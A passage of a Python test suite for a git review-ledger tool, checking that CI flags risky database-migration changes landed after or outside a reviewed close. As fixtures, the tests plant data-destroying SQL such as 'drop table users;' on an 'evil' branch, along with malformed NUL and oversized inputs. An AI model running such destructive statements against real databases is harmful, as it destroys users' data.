        self.assertTrue([d for d in found if d.startswith("BREAKER_MISSING") and "dimension security" in d], found)

    def test_HARN_022_S3_breaker21_a_history_past_the_version_cap_counts_as_risky_ESC_401(self):
        found = self.flipped_story(3, False, env={"KEELOKIT_STORY_VERSIONS_CAP": "2"})
        self.assertTrue([d for d in found if d.startswith("BREAKER_MISSING") and "more than 2 versions" in d], found)

    def test_HARN_022_S3_breaker21_a_pull_request_never_brings_the_rules_since_ESC_401(self):
        self.repos = getattr(self, "repos", 0) + 1
        repo = GitRepo(self.tmp, name=f"q{self.repos}")
        repo.commit("docs: plan\n\nNo-story: docs", {path_of("X-001"): story("X-001", touches=(self.MIG,)),
                                                     self.MIG: "a\n"})
        since = repo.commit("chore: adopt\n\nNo-story: harness")
        repo.git("checkout", "-q", "-b", "evil")
        repo.commit("docs: tweak migration\n\nNo-story: docs", {self.MIG: "drop table users;\n"})
        named = repo.commit("docs: notes\n\nNo-story: docs")
        repo.git("checkout", "-q", "main")
        harness(repo, "chore: risky\n\nNo-story: harness", {RISKY: RISKY_TOML + f'since = "{named}"\n'})
        repo.state(f'[ledger]\nsince = "{since}"\nenforce = "block"\n')
        repo.publish()
        repo.git("push", "-q", "origin", "evil")
        clone = tb.BreakerPullRequestTest.pull_request(self, repo, "evil", number=314)
        self.assertIn("RISKY_NO_STORY", self.errors(clone, "--ci", env=PR_ENV))


class HarnRound22Test(BreakerCase):
    """HARN-022 cold breaker, round 22 (ESC-402): from the round's probes. A person's Decision covers only what the
    close that brought its line reaches, never a later re-close; a pull request is judged on the trunk commit GitHub
    merged it into, never a newer trunk tip."""

    MIG = HarnRound21Test.MIG
    errors = HarnRound21Test.errors
    new = HarnRound21Test.new

    def decided_then_reclosed(self, variant: str, pull_request: bool, number: int = 0) -> list[str]:
        text = story("X-001", touches=(self.MIG,))
        repo, _ = self.new(files={path_of("X-001"): text})
        h1 = repo.commit("feat: x\n\nPart-of: X-001", {self.MIG: "create table a();\n"})
        rec = text + "\n## Breaker rounds\n"
        if variant == "clean":
            rec += round_line(1, h1)
        elif variant == "decided_later":
            rec += round_line(1, h1, "1 finding: ESC-1 · not fixed")
        else:
            rec += round_line(1, h1, "1 finding: ESC-1 · not fixed") + "- Decision · Leo · 2026-11-28 · land as it is\n"
        repo.commit("feat: X\n\nDone.\n\nStory: X-001", {path_of("X-001"): rec})
        repo.publish()
        if pull_request:
            repo.git("checkout", "-q", "-b", "later")
        if variant == "decided_later":  # a person decides after the close; unreviewed work, then a re-close
            rec += "- Decision · Leo · 2026-11-28 · land as it is\n"
            repo.commit("docs: a person decides X\n\nPart-of: X-001", {path_of("X-001"): rec})
        if variant == "self":
            repo.commit("feat: x unreviewed\n\nMore work.\n\nStory: X-001", {self.MIG: "drop table a;\n"})
        else:
            repo.commit("feat: x unreviewed\n\nPart-of: X-001", {self.MIG: "drop table a;\n"})
            repo.commit("chore: re-close X\n\nRe-closed.\n\nStory: X-001", {path_of("X-001"): rec + "\n"})
        if not pull_request:
            repo.publish()
            return self.errors(repo, "--ci")
        repo.git("push", "-q", "origin", "later")
        repo.git("checkout", "-q", "main")
        return self.errors(tb.BreakerPullRequestTest.pull_request(self, repo, "later", number=number), "--ci", env=PR_ENV)

    def test_HARN_022_S3_breaker22_an_old_decision_never_covers_a_later_reclose_ESC_402(self):
        for n, variant in enumerate(("decided", "self", "clean", "decided_later")):
            for pull_request in (False, True):
                with self.subTest(variant=variant, pull_request=pull_request):
                    self.assertIn("RISKY_AFTER_CLOSE", self.decided_then_reclosed(variant, pull_request, 321 + n))

    def test_HARN_022_S1_breaker22_a_pull_request_is_judged_on_the_trunk_it_was_merged_into_ESC_402(self):
        for stale in (True, False):
            with self.subTest(stale=stale):
                text = story("Y-001", touches=(self.MIG,))
                repo, _ = self.new(files={path_of("Y-001"): text})
                repo.git("checkout", "-q", "-b", "feature")
                repo.commit("docs: readme\n\nNo-story: docs", {"README.md": "hi\n"})
                repo.git("push", "-q", "origin", "feature")
                repo.git("checkout", "-q", "main")

                def move_main() -> None:
                    h = repo.commit("feat: y\n\nPart-of: Y-001", {self.MIG: "create table y();\n"})
                    repo.commit("feat: Y\n\nDone.\n\nStory: Y-001",
                                {path_of("Y-001"): text + "\n## Breaker rounds\n" + round_line(1, h)})
                    repo.publish()
                if not stale:
                    move_main()
                number = 331 + stale
                main, tip = repo.sha("origin/main"), repo.sha("origin/feature")
                repo.git("checkout", "-q", "--detach", main)
                repo.git("merge", "-q", "--no-ff", "-m", "Merge", tip, when=repo.next_date())
                repo.git("push", "-q", "origin", f"HEAD:refs/pull/{number}/merge")
                repo.git("checkout", "-q", "main")
                if stale:
                    move_main()  # the trunk moves before the job runs
                state = (repo.path / ".keelokit/state.toml").read_text()
                ci = self.tmp / f"ci-{number}"
                ci.mkdir()
                run = GitRepo.run
                run(repo, ["git", "init", "-q"], ci)
                run(repo, ["git", "remote", "add", "origin", f"file://{repo.bare}"], ci)
                run(repo, ["git", "fetch", "-q", "--prune", "origin", "+refs/heads/*:refs/remotes/origin/*"], ci)
                run(repo, ["git", "fetch", "-q", "origin", f"+refs/pull/{number}/merge:refs/remotes/pull/{number}/merge"], ci)
                run(repo, ["git", "checkout", "-q", "--detach", f"refs/remotes/pull/{number}/merge"], ci)
                clone = GitRepo(self.tmp, existing=ci)
                clone.state(state)
                code, diffs = self.check(clone, "--ci", env=PR_ENV)
                self.assertEqual([d["code"] for d in diffs if d["level"] == "error"], [])
                self.assertNotIn("MERGED_VIEW_BASE", [d["code"] for d in diffs])
                self.assertEqual(self.errors(repo, "--ci"), [])


class HarnRound23Test(BreakerCase):
    """HARN-022 cold breaker, round 23 (ESC-403): from the round's probes. A Decision line's add is found only in the
    story's own file, its earlier names followed, by whole raw lines: another story's text never bounds it, a
    look-alike line elsewhere never widens it, and no line text goes to git's argv."""

    MIG = HarnRound21Test.MIG
    MIG2 = "db/migrations/0002.sql"
    DEC = "- Decision · Leo · 2026-11-28 · land as it is\n"
    errors = HarnRound21Test.errors
    new = HarnRound21Test.new

    @staticmethod
    def rounds(h: str, n: int = 3) -> str:
        return "\n## Breaker rounds\n" + "".join(round_line(i, h, f"1 finding: ESC-{i} · fixed in the commit after")
                                                for i in range(1, n + 1))

    def decided_story(self, repo: GitRepo, sid: str, mig: str, text: str, dec: str, base: str = "origin/main") -> None:
        """build-story at the cap: work, a fix after the last round's head, a sync merge of main, the Decision in
        the close; the branch pushed."""
        repo.git("checkout", "-q", "-b", sid, base)
        h = repo.commit(f"feat: {sid}\n\nPart-of: {sid}", {mig: "create table a();\n"})
        repo.commit(f"fix: {sid} round 3\n\nPart-of: {sid}", {mig: "create table a(id int);\n"})
        repo.git("fetch", "-q", "origin")
        repo.git("merge", "-q", "--no-ff", "-m", "Merge origin/main", "origin/main", when=repo.next_date())
        repo.commit(f"feat: {sid}\n\nDone.\n\nStory: {sid}", {path_of(sid): text + self.rounds(h) + dec})
        repo.git("push", "-q", "origin", sid)
        repo.git("checkout", "-q", "main")

    def land(self, repo: GitRepo, branch: str) -> None:
        repo.git("merge", "-q", "--no-ff", "-m", f"Merge {branch}", f"origin/{branch}", when=repo.next_date())
        repo.publish()

    def test_HARN_022_S1_breaker23_another_storys_same_decision_never_reddens_a_story_ESC_403(self):
        x, y = story("X-001", touches=(self.MIG,)), story("Y-001", touches=(self.MIG2,))
        for n, order in enumerate(("y_first", "x_first")):
            with self.subTest(order=order):
                repo, _ = self.new(files={path_of("X-001"): x, path_of("Y-001"): y})
                if order == "y_first":
                    self.decided_story(repo, "Y-001", self.MIG2, y, self.DEC)
                    self.land(repo, "Y-001")
                    self.decided_story(repo, "X-001", self.MIG, x, self.DEC)
                    clone = tb.BreakerPullRequestTest.pull_request(self, repo, "X-001", number=341)
                    self.assertEqual(self.errors(clone, "--ci", env=PR_ENV), [])
                    self.land(repo, "X-001")
                else:
                    repo.git("branch", "y-fork", "main")  # forked before X closes
                    self.decided_story(repo, "X-001", self.MIG, x, self.DEC)
                    self.land(repo, "X-001")
                    self.assertEqual(self.errors(repo, "--ci"), [])
                    repo.git("push", "-q", "origin", "y-fork")
                    self.decided_story(repo, "Y-001", self.MIG2, y, self.DEC, base="y-fork")
                    self.land(repo, "Y-001")
                self.assertEqual(self.errors(repo, "--ci"), [])

    def test_HARN_022_S1_breaker23_prose_quoting_a_decision_never_reddens_its_story_ESC_403(self):
        x, z = story("X-001", touches=(self.MIG,)), story("Z-001")
        dec = "- Decision · Leo · 2026-11-28 · land\n"
        note = "\nContext: like X-001, we wrote `- Decision · Leo · 2026-11-28 · land as it is` there\n"
        for pull_request in (False, True):
            with self.subTest(pull_request=pull_request):
                repo, _ = self.new(files={path_of("X-001"): x, path_of("Z-001"): z})
                repo.git("branch", "note", "main")
                self.decided_story(repo, "X-001", self.MIG, x, dec)
                self.land(repo, "X-001")
                self.assertEqual(self.errors(repo, "--ci"), [])
                repo.git("checkout", "-q", "note")
                repo.commit("docs: Z note\n\nNo-story: docs", {path_of("Z-001"): z + note})
                repo.git("push", "-q", "origin", "note")
                repo.git("checkout", "-q", "main")
                if pull_request:
                    clone = tb.BreakerPullRequestTest.pull_request(self, repo, "note", number=343)
                    self.assertEqual(self.errors(clone, "--ci", env=PR_ENV), [])
                else:
                    self.land(repo, "note")
                    self.assertEqual(self.errors(repo, "--ci"), [])

    def test_HARN_022_S3_breaker23_a_look_alike_decision_line_never_widens_the_cover_ESC_403(self):
        x, z = story("X-001", touches=(self.MIG,)), story("Z-001")
        dec = b"- Decision \xc2\xb7 Leo \xc2\xb7 2026-11-28 \xc2\xb7 land as it is \xff\n"
        for pull_request in (False, True):
            with self.subTest(pull_request=pull_request):
                repo, _ = self.new(files={path_of("X-001"): x, path_of("Z-001"): z})
                h = repo.commit("feat: x\n\nPart-of: X-001", {self.MIG: "create table a();\n"})
                rounds = "\n## Breaker rounds\n" + "".join(round_line(n, h, f"1 finding: ESC-{n} · not fixed")
                                                          for n in (1, 2, 3))
                (repo.path / path_of("X-001")).write_bytes((x + rounds).encode() + dec)
                repo.commit("feat: X\n\nDone.\n\nStory: X-001")
                repo.publish()
                if pull_request:
                    repo.git("checkout", "-q", "-b", "later")
                repo.commit("feat: x unreviewed\n\nPart-of: X-001", {self.MIG: "drop table a;\n"})
                look_alike = dec.decode("utf-8", errors="replace")
                repo.commit("docs: Z note\n\nNo-story: docs", {path_of("Z-001"): z + "\n" + look_alike})
                repo.commit("chore: re-close X\n\nRe-closed.\n\nStory: X-001")
                if pull_request:
                    repo.git("push", "-q", "origin", "later")
                    repo.git("checkout", "-q", "main")
                    clone = tb.BreakerPullRequestTest.pull_request(self, repo, "later", number=345)
                    self.assertIn("RISKY_AFTER_CLOSE", self.errors(clone, "--ci", env=PR_ENV))
                else:
                    repo.publish()
                    self.assertIn("RISKY_AFTER_CLOSE", self.errors(repo, "--ci"))

    def test_HARN_022_S3_breaker23_a_nul_or_huge_decision_line_never_crashes_check_ESC_403(self):
        x = story("X-001", touches=(self.MIG,))
        for what, tail in (("nul", "land\x00 as it is"), ("long", "land " + "x" * 140000)):
            with self.subTest(what=what):
                repo, _ = self.new(files={path_of("X-001"): x})
                h = repo.commit("feat: x\n\nPart-of: X-001", {self.MIG: "create table a();\n"})
                rec = x + "\n## Breaker rounds\n" + round_line(1, h, "1 finding: ESC-1 · not fixed")
                repo.commit("feat: X\n\nDone.\n\nStory: X-001",
                            {path_of("X-001"): rec + f"- Decision · Leo · 2026-11-28 · {tail}\n"})
                repo.publish()
                r = repo.ledger("check", "--json", "--ci")
                self.assertIn(r.returncode, (0, 1), r.stderr[-500:])
                self.assertNotIn("the ledger failed", r.stderr)


class HarnRound24Test(BreakerCase):
    """HARN-022 cold breaker, round 24 (ESC-404): from the round's probes. A Decision line's add is found by the
    story's id over the whole stories glob, never by following a path: a move git does not pair, or a copy, is never
    the add (it descends from the close that wrote the line), and a rename on main never hides the close's add."""

    MIG = HarnRound21Test.MIG
    NEW = "backlog/stories/X-001-renamed.md"
    COPY = "backlog/stories/A-X-001-copy.md"
    errors = HarnRound21Test.errors
    new = HarnRound21Test.new

    def test_HARN_022_S3_breaker24_a_moved_or_copied_story_file_never_redates_a_decision_ESC_404(self):
        x = story("X-001", touches=(self.MIG,))
        number = 440
        for variant in ("control", "move2", "copy"):
            for pull_request in (False, True):
                number += 1
                with self.subTest(variant=variant, pull_request=pull_request):
                    repo, _ = self.new(files={path_of("X-001"): x})
                    h = repo.commit("feat: x\n\nPart-of: X-001", {self.MIG: "create table a();\n"})
                    rec = x + "\n## Breaker rounds\n" + "".join(
                        round_line(n, h, f"1 finding: ESC-{n} · not fixed") for n in (1, 2, 3))
                    rec += "- Decision · Leo · 2026-11-28 · land as it is\n"
                    repo.commit("feat: X\n\nDone.\n\nStory: X-001", {path_of("X-001"): rec})
                    repo.publish()
                    if pull_request:
                        repo.git("checkout", "-q", "-b", "later")
                    repo.commit("feat: x unreviewed\n\nPart-of: X-001", {self.MIG: "drop table a;\n"})
                    if variant == "control":
                        repo.commit("chore: re-close X\n\nRe-closed.\n\nStory: X-001", {path_of("X-001"): rec + "\n"})
                    elif variant == "move2":  # deleted, then added under a new name: no rename pair
                        repo.git("rm", "-q", path_of("X-001"))
                        repo.git("commit", "-q", "-m", "docs: move X (1/2)\n\nNo-story: docs", when=repo.next_date())
                        repo.commit("docs: move X (2/2)\n\nNo-story: docs", {self.NEW: rec})
                        repo.commit("chore: re-close X\n\nRe-closed.\n\nStory: X-001", {self.NEW: rec + "\n"})
                    else:  # a byte-identical copy at a path that sorts first, the original kept
                        repo.commit("chore: re-close X\n\nRe-closed.\n\nStory: X-001", {self.COPY: rec})
                    if pull_request:
                        repo.git("push", "-q", "origin", "later")
                        repo.git("checkout", "-q", "main")
                        clone = tb.BreakerPullRequestTest.pull_request(self, repo, "later", number=number)
                        self.assertIn("RISKY_AFTER_CLOSE", self.errors(clone, "--ci", env=PR_ENV))
                    else:
                        repo.publish()
                        self.assertIn("RISKY_AFTER_CLOSE", self.errors(repo, "--ci"))

    def test_HARN_022_S1_breaker24_a_rename_on_main_never_hides_a_decisions_add_ESC_404(self):
        x = story("X-001", touches=(self.MIG,))
        number = 450
        for rename in (False, True):
            for pull_request in (False, True):
                number += 1
                with self.subTest(rename=rename, pull_request=pull_request):
                    repo, _ = self.new(files={path_of("X-001"): x})
                    repo.git("checkout", "-q", "-b", "x")
                    h = repo.commit("feat: x\n\nPart-of: X-001", {self.MIG: "create table a();\n"})
                    repo.commit("fix: x finding\n\nPart-of: X-001", {self.MIG: "create table a(id int);\n"})
                    rec = x + "\n## Breaker rounds\n" + "".join(
                        round_line(n, h, f"1 finding: ESC-{n} · fixed after") for n in (1, 2, 3))
                    rec += "- Decision · Leo · 2026-11-28 · land as it is\n"
                    repo.commit("feat: X\n\nDone.\n\nStory: X-001", {path_of("X-001"): rec})
                    repo.git("push", "-q", "origin", "x")
                    repo.git("checkout", "-q", "main")
                    if rename:
                        repo.git("mv", path_of("X-001"), self.NEW)
                        repo.git("commit", "-q", "-m", "docs: rename X's file\n\nNo-story: docs", when=repo.next_date())
                    else:
                        repo.commit("docs: other\n\nNo-story: docs", {"docs/a.md": "a\n"})
                    repo.publish()
                    if pull_request:
                        clone = tb.BreakerPullRequestTest.pull_request(self, repo, "x", number=number)
                        self.assertEqual(self.errors(clone, "--ci", env=PR_ENV), [])
                    else:
                        repo.git("merge", "-q", "--no-ff", "-m", "Merge x", "origin/x", when=repo.next_date())
                        repo.publish()
                        self.assertEqual(self.errors(repo, "--ci"), [])


class HarnRound25Test(BreakerCase):
    """HARN-022 cold breaker, round 25 (ESC-405): from the round's probe. A Decision covers more than its round head's
    ancestry only when its line was added once, under a readable id, and never removed: a merge's own resolution is
    an add, the id is read leniently, and a removal, or a first version with no front matter or no id, poisons it."""

    MIG = HarnRound21Test.MIG
    DEC = "- Decision · Leo · 2026-11-28 · land as it is\n"
    errors = HarnRound21Test.errors
    new = HarnRound21Test.new

    def decided(self, variant: str, fixed_after: bool = False) -> tuple[GitRepo, str, str]:
        """X closed with a decided round at the cap, the Decision written as `variant` says; (repo, text, record)."""
        x = story("X-001", touches=(self.MIG,))
        repo, _ = self.new(files={path_of("X-001"): x})
        h = repo.commit("feat: x\n\nPart-of: X-001", {self.MIG: "create table a();\n"})
        if fixed_after:
            repo.commit("fix: round 3 finding\n\nPart-of: X-001", {self.MIG: "create table a(id int);\n"})
        rounds = "\n## Breaker rounds\n" + "".join(round_line(n, h, f"1 finding: ESC-{n} · fixed after")
                                                  for n in (1, 2, 3))
        rec = x + rounds + self.DEC
        if variant == "plant":  # the commit writing the Decision has a front matter that does not parse
            repo.commit("docs: X rounds\n\nPart-of: X-001", {path_of("X-001"): rec.replace("wave = 1\n", "wave = 1,\n")})
            repo.commit("feat: X\n\nDone.\n\nStory: X-001", {path_of("X-001"): rec})
        elif variant == "bare":  # the Decision first written in a version with no front matter
            repo.commit("docs: X rounds\n\nPart-of: X-001", {path_of("X-001"): rounds.lstrip("\n") + self.DEC})
            repo.commit("feat: X\n\nDone.\n\nStory: X-001", {path_of("X-001"): rec})
        elif variant == "plant_merge":  # the Decision written in a merge's own resolution
            repo.commit("docs: X rounds\n\nPart-of: X-001", {path_of("X-001"): x + rounds})
            repo.git("checkout", "-q", "-b", "side", "HEAD~1")
            repo.commit("docs: other\n\nNo-story: docs", {"README.md": "hi\n"})
            repo.git("checkout", "-q", "main")
            repo.git("merge", "-q", "--no-ff", "--no-commit", "side")
            (repo.path / path_of("X-001")).write_text(rec)
            repo.git("add", path_of("X-001"))
            repo.git("commit", "-q", "-m", "Merge side\n\nPart-of: X-001", when=repo.next_date())
            repo.commit("feat: X\n\nDone.\n\nStory: X-001", {"NOTES.md": "done\n"})
        else:
            repo.commit("feat: X\n\nDone.\n\nStory: X-001", {path_of("X-001"): rec})
        repo.publish()
        return repo, x + rounds, rec

    def test_HARN_022_S3_breaker25_a_removed_and_restored_decision_never_covers_later_work_ESC_405(self):
        number = 460
        for variant in ("control", "plant", "plant_merge"):
            for pull_request in (False, True):
                number += 1
                with self.subTest(variant=variant, pull_request=pull_request):
                    repo, without, rec = self.decided(variant)
                    if pull_request:
                        repo.git("checkout", "-q", "-b", "later")
                    repo.commit("feat: x unreviewed\n\nPart-of: X-001", {self.MIG: "drop table a;\n"})
                    repo.commit("docs: tidy X\n\nPart-of: X-001", {path_of("X-001"): without})
                    repo.commit("docs: tidy X back\n\nPart-of: X-001", {path_of("X-001"): rec})
                    repo.commit("chore: re-close X\n\nRe-closed.\n\nStory: X-001", {"NOTES.md": "again\n"})
                    if pull_request:
                        repo.git("push", "-q", "origin", "later")
                        repo.git("checkout", "-q", "main")
                        clone = tb.BreakerPullRequestTest.pull_request(self, repo, "later", number=number)
                        self.assertIn("RISKY_AFTER_CLOSE", self.errors(clone, "--ci", env=PR_ENV))
                    else:
                        repo.publish()
                        self.assertIn("RISKY_AFTER_CLOSE", self.errors(repo, "--ci"))

    def test_HARN_022_S1_breaker25_a_decision_in_a_merge_resolution_covers_its_fix_ESC_405(self):
        repo, _, _ = self.decided("plant_merge", fixed_after=True)
        self.assertEqual(self.errors(repo, "--ci"), [])

    def test_HARN_022_S1_breaker25_a_removed_and_restored_decision_still_lands_its_close_ESC_405_ESC_406(self):
        # ESC-406: the line's history is never read; the Decision covers its first close, the fix included
        repo, without, rec = self.decided("control", fixed_after=True)
        self.assertEqual(self.errors(repo, "--ci"), [])
        repo.commit("docs: tidy X\n\nPart-of: X-001", {path_of("X-001"): without})
        repo.commit("docs: tidy X back\n\nPart-of: X-001", {path_of("X-001"): rec})
        repo.publish()
        self.assertEqual(self.errors(repo, "--ci"), [])

    def test_HARN_022_S1_breaker25_a_decision_first_written_without_front_matter_lands_its_close_ESC_405_ESC_406(self):
        repo, _, _ = self.decided("bare", fixed_after=True)
        self.assertEqual(self.errors(repo, "--ci"), [])


class HarnRound26Test(BreakerCase):
    """HARN-022 cold breaker, round 26 (ESC-406): from the round's probes. A decided round covers what its head saw
    and what the earliest live closes after it reach, by the commit graph alone; the Decision line's history is never
    read, so no text elsewhere, stories-glob move or id typo changes what it covers."""

    MIG = HarnRound21Test.MIG
    DEC = "- Decision · Leo · 2026-11-28 · land as it is\n"
    errors = HarnRound21Test.errors
    new = HarnRound21Test.new

    def test_HARN_022_S1_breaker26_a_readme_quoting_a_decision_never_reddens_its_story_ESC_406(self):
        x = story("X-001", touches=(self.MIG,))
        readme = "# Stories\n\nA decided story ends its rounds with a line such as:\n\n" + self.DEC
        number = 470
        for when in ("before", "during"):
            for pull_request in (False, True):
                number += 1
                with self.subTest(when=when, pull_request=pull_request):
                    repo, _ = self.new(files={path_of("X-001"): x})
                    if when == "before":
                        repo.commit("docs: stories readme\n\nNo-story: docs", {"backlog/stories/README.md": readme})
                        repo.publish()
                    repo.git("checkout", "-q", "-b", "x")
                    h = repo.commit("feat: x\n\nPart-of: X-001", {self.MIG: "create table a();\n"})
                    repo.commit("fix: x round 3\n\nPart-of: X-001", {self.MIG: "create table a(id int);\n"})
                    if when == "during":
                        repo.git("checkout", "-q", "main")
                        repo.commit("docs: stories readme\n\nNo-story: docs", {"backlog/stories/README.md": readme})
                        repo.publish()
                        repo.git("checkout", "-q", "x")
                    repo.git("fetch", "-q", "origin")
                    repo.git("merge", "-q", "--no-ff", "-m", "Merge origin/main", "origin/main", when=repo.next_date())
                    rounds = "\n## Breaker rounds\n" + "".join(round_line(n, h, f"1 finding: ESC-{n} · fixed after")
                                                              for n in (1, 2, 3))
                    repo.commit("feat: X\n\nDone.\n\nStory: X-001", {path_of("X-001"): x + rounds + self.DEC})
                    repo.git("push", "-q", "origin", "x")
                    repo.git("checkout", "-q", "main")
                    if pull_request:
                        clone = tb.BreakerPullRequestTest.pull_request(self, repo, "x", number=number)
                        self.assertEqual(self.errors(clone, "--ci", env=PR_ENV), [])
                    else:
                        repo.git("merge", "-q", "--no-ff", "-m", "Merge x", "origin/x", when=repo.next_date())
                        repo.publish()
                        self.assertEqual(self.errors(repo, "--ci"), [])

    def test_HARN_022_S3_breaker26_moving_the_stories_glob_never_widens_a_decision_ESC_406(self):
        x = story("X-001", touches=(self.MIG,))
        for variant in ("no_move", "move_before", "move_after"):
            with self.subTest(variant=variant):
                self.repos = getattr(self, "repos", 0) + 1
                repo = GitRepo(self.tmp, name=f"g{self.repos}")
                repo.commit("docs: plan\n\nNo-story: docs", {path_of("X-001"): x})
                since = repo.commit("chore: adopt\n\nNo-story: harness")
                repo.state(f'[ledger]\nsince = "{since}"\nenforce = "block"\n')
                repo.git("add", "-f", ".keelokit/state.toml")
                repo.commit("chore: state\n\nNo-story: harness")
                harness(repo, "chore: risky\n\nNo-story: harness", {RISKY: RISKY_TOML})
                repo.publish()
                h = repo.commit("feat: x\n\nPart-of: X-001", {self.MIG: "create table a();\n"})
                rounds = "\n## Breaker rounds\n" + "".join(round_line(n, h, f"1 finding: ESC-{n} · not fixed")
                                                          for n in (1, 2, 3))
                repo.commit("feat: X\n\nDone.\n\nStory: X-001", {path_of("X-001"): x + rounds + self.DEC})
                repo.publish()

                def move() -> None:
                    repo.git("mv", "backlog/stories", "backlog/s")
                    repo.state(f'[ledger]\nsince = "{since}"\nenforce = "block"\nstories = "backlog/s/*.md"\n')
                    repo.git("add", "-f", ".keelokit/state.toml")
                    repo.commit("chore: move stories\n\nPart-of: X-001")
                if variant == "move_before":
                    move()
                repo.commit("feat: x unreviewed\n\nPart-of: X-001", {self.MIG: "drop table a;\n"})
                if variant == "move_after":
                    move()
                repo.commit("chore: re-close X\n\nRe-closed.\n\nStory: X-001", {"NOTES.md": "again\n"})
                repo.publish()
                self.assertIn("RISKY_AFTER_CLOSE", self.errors(repo, "--ci"))

    def test_HARN_022_S3_breaker26_a_decision_written_under_another_id_never_widens_ESC_406(self):
        x = story("X-001", touches=(self.MIG,))
        number = 480
        for typo in (False, True):
            for pull_request in (False, True):
                number += 1
                with self.subTest(typo=typo, pull_request=pull_request):
                    repo, _ = self.new(files={path_of("X-001"): x})
                    h = repo.commit("feat: x\n\nPart-of: X-001", {self.MIG: "create table a();\n"})
                    rounds = "\n## Breaker rounds\n" + "".join(round_line(n, h, f"1 finding: ESC-{n} · not fixed")
                                                              for n in (1, 2, 3))
                    rec = x + rounds + self.DEC
                    if typo:
                        repo.commit("docs: X rounds\n\nPart-of: X-001",
                                    {path_of("X-001"): rec.replace('id = "X-001"', 'id = "X-002"')})
                    repo.commit("feat: X\n\nDone.\n\nStory: X-001", {path_of("X-001"): rec})
                    repo.publish()
                    if pull_request:
                        repo.git("checkout", "-q", "-b", "later")
                    repo.commit("feat: x unreviewed\n\nPart-of: X-001", {self.MIG: "drop table a;\n"})
                    literal = rec.replace('id = "X-001"', "id = 'X-001'")
                    repo.commit("docs: X id style\n\nPart-of: X-001", {path_of("X-001"): literal})
                    repo.commit("docs: tidy X\n\nPart-of: X-001", {path_of("X-001"): literal.replace(self.DEC, "")})
                    repo.commit("docs: tidy X back\n\nPart-of: X-001", {path_of("X-001"): rec})
                    repo.commit("chore: re-close X\n\nRe-closed.\n\nStory: X-001", {"NOTES.md": "again\n"})
                    if pull_request:
                        repo.git("push", "-q", "origin", "later")
                        repo.git("checkout", "-q", "main")
                        clone = tb.BreakerPullRequestTest.pull_request(self, repo, "later", number=number)
                        self.assertIn("RISKY_AFTER_CLOSE", self.errors(clone, "--ci", env=PR_ENV))
                    else:
                        repo.publish()
                        self.assertIn("RISKY_AFTER_CLOSE", self.errors(repo, "--ci"))


class HarnRound27Test(BreakerCase):
    """HARN-022 cold breaker, round 27 (ESC-407): from the round's probe. A decided round's first close is taken
    among every close ever made, reverted ones included: reverting it voids the Decision's wider cover, and a
    re-close after unreviewed work needs a new round."""

    MIG = HarnRound21Test.MIG
    DEC = "- Decision · Leo · 2026-11-28 · land as it is\n"
    errors = HarnRound21Test.errors
    new = HarnRound21Test.new

    def test_HARN_022_S3_breaker27_reverting_the_decided_first_close_voids_its_wider_cover_ESC_407(self):
        x = story("X-001", touches=(self.MIG,))
        number = 490
        for in_close in (False, True):
            for revert in (False, True):
                for pull_request in (False, True):
                    number += 1
                    with self.subTest(in_close=in_close, revert=revert, pull_request=pull_request):
                        repo, _ = self.new(files={path_of("X-001"): x})
                        h = repo.commit("feat: x\n\nPart-of: X-001", {self.MIG: "create table a();\n"})
                        rec = x + "\n## Breaker rounds\n" + "".join(
                            round_line(n, h, f"1 finding: ESC-{n} · not fixed") for n in (1, 2, 3)) + self.DEC
                        if in_close:
                            c1 = repo.commit("feat: X\n\nDone.\n\nStory: X-001", {path_of("X-001"): rec})
                        else:
                            repo.commit("docs: X rounds\n\nPart-of: X-001", {path_of("X-001"): rec})
                            c1 = repo.commit("feat: X\n\nDone.\n\nStory: X-001", {"NOTES.md": "closed\n"})
                        repo.publish()
                        self.assertEqual(self.errors(repo, "--ci"), [])
                        if pull_request:
                            repo.git("checkout", "-q", "-b", "later")
                        if revert:
                            repo.git("revert", "--no-edit", c1, when=repo.next_date())
                            repo.git("commit", "-q", "--amend", "-m",
                                     f'Revert "feat: X"\n\nThis reverts commit {c1}.\n\nPart-of: X-001',
                                     when=repo.next_date())
                        repo.commit("feat: x unreviewed\n\nPart-of: X-001", {self.MIG: "drop table a;\n"})
                        files = {"NOTES.md": "closed again\n"}
                        if in_close:
                            files[path_of("X-001")] = rec
                        repo.commit("chore: re-close X\n\nRe-closed.\n\nStory: X-001", files)
                        if pull_request:
                            repo.git("push", "-q", "origin", "later")
                            repo.git("checkout", "-q", "main")
                            clone = tb.BreakerPullRequestTest.pull_request(self, repo, "later", number=number)
                            self.assertIn("RISKY_AFTER_CLOSE", self.errors(clone, "--ci", env=PR_ENV))
                        else:
                            repo.publish()
                            self.assertIn("RISKY_AFTER_CLOSE", self.errors(repo, "--ci"))


class HarnRound28Test(BreakerCase):
    """HARN-022 cold breaker, round 28 (ESC-408): from the round's probe. A Decision's wider cover needs every close
    of the story to be ordered with the decided round's head: a close concurrent with it (a rebase or squash landing)
    voids it; two concurrent closes that both descend from the head still give their common ancestry."""

    MIG = HarnRound21Test.MIG
    DEC = "- Decision · Leo · 2026-11-28 · land as it is\n"
    errors = HarnRound21Test.errors
    new = HarnRound21Test.new

    def test_HARN_022_S3_breaker28_a_rebased_close_voids_a_decisions_wider_cover_ESC_408(self):
        x = story("X-001", touches=(self.MIG,))
        number = 500
        for risky_work in (False, True):
            for decided in (True, False):
                for pull_request in (False, True):
                    number += 1
                    with self.subTest(risky_work=risky_work, decided=decided, pull_request=pull_request):
                        repo, _ = self.new(files={path_of("X-001"): x})
                        repo.git("checkout", "-q", "-b", "x")
                        work = {self.MIG: "create table a();\n"} if risky_work else {"src/x.py": "x = 1\n"}
                        h = repo.commit("feat: x\n\nPart-of: X-001", work)
                        rounds = "\n## Breaker rounds\n" + "".join(round_line(
                            k, h, "1 finding: ESC-%d · not fixed" % k if decided or k < 3 else "clean") for k in (1, 2, 3))
                        repo.commit("docs: X rounds\n\nPart-of: X-001",
                                    {path_of("X-001"): x + rounds + (self.DEC if decided else "")})
                        repo.commit("feat: X\n\nDone.\n\nStory: X-001", {"NOTES.md": "closed\n"})
                        repo.git("checkout", "-q", "main")
                        repo.commit("docs: other\n\nNo-story: docs", {"README.md": "hi\n"})
                        repo.git("checkout", "-q", "-b", "xr", "x")
                        repo.git("rebase", "-q", "main")
                        repo.git("checkout", "-q", "main")
                        repo.git("merge", "-q", "--ff-only", "xr")
                        repo.publish()
                        if pull_request:
                            repo.git("checkout", "-q", "-b", "later")
                        repo.git("merge", "-q", "--no-ff", "-m", "Merge the reviewed head\n\nPart-of: X-001", h,
                                 when=repo.next_date())
